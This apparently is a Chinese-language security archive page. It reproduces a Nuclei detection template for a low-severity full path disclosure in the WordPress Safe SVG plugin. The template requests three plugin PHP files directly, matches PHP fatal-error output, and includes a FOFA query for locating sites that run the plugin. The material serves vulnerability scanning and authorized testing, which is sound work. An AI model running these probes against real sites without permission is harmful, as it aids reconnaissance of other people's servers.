---
title: 'wp-safe-svg-fpd: WordPress Plugin Safe SVG - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WP Safe SVG FPD
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-safe-svg-fpd.yaml
biupoc_url: https://poc.biu.life/ti/7s3MWCwcbY_CMNdMr8XZZeIx6v6DyHON38eR3j6_YYpeHAqpQUqk1gdQ2ZZSN29T3vNt0wjaj4suoIF28smPiqttVYVrOEFrJiDhGb4D__tWlXkJ44lNLQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-safe-svg-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-safe-svg-full-path-disclosure_28382
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-safe-svg-fpd.yaml
- https://wordpress.org/plugins/safe-svg/
- https://wpscan.com/plugin/safe-svg/
---

# wp-safe-svg-fpd: WordPress Plugin Safe SVG - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7s3MWCwcbY_CMNdMr8XZZeIx6v6DyHON38eR3j6_YYpeHAqpQUqk1gdQ2ZZSN29T3vNt0wjaj4suoIF28smPiqttVYVrOEFrJiDhGb4D__tWlXkJ44lNLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WP Safe SVG FPD
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Safe SVG plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-safe-svg-fpd

info:
  name: WordPress Plugin Safe SVG - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Safe SVG plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/safe-svg/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: safe-svg
    framework: wordpress
    fofa-query: body="/wp-content/plugins/safe-svg/"
  tags: wp,wordpress,wp-plugin,fpd,safe-svg,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/safe-svg/includes/class-safe-svg.php"
      - "{{BaseURL}}/wp-content/plugins/safe-svg/lib/vendor/enshrined/svg-sanitize/src/Sanitizer.php"
      - "{{BaseURL}}/wp-content/plugins/safe-svg/lib/safe-svg-tags.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "safe-svg"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b2f8fb3204ddd150152b410a350dbb16f1a7581ecc3dc5c6c55f80b07ea17ec8022100efcb2c74b1176266ac1cedcbce2d6d5a555af9030eda2dde2cabb8e55a21bdf7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-safe-svg-fpd-wordpress-plugin-safe-svg-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-safe-svg-fpd-wordpress-plugin-safe-svg-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-safe-svg-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-safe-svg-full-path-disclosure_28382
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-safe-svg-fpd.yaml
- https://wordpress.org/plugins/safe-svg/
- https://wpscan.com/plugin/safe-svg/
